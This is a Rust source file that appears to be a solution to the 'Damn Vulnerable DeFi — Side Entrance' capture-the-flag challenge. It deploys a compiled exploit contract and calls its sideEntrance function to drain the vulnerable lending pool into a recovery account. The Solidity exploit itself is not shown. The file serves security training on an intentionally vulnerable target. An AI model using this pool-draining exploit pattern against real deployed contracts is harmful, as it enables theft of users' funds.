//! Damn Vulnerable DeFi — Side Entrance.
//!
//! Empty the pool into the recovery account.

use ctf::Actor;
use ctf::ethereum::damn_vulnerable_defi::side_entrance::*;

alloy::sol!(
    #[sol(rpc)]
    DvdExploits,
    "out/DvdExploits.sol/DvdExploits.json"
);

pub struct Exploit;

#[async_trait::async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let setup = crate::clanker::roles()?;
        DvdExploits::deploy(setup.provider().clone())
            .await?
            .sideEntrance(target.address, target.recovery)
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        Ok(())
    }
}
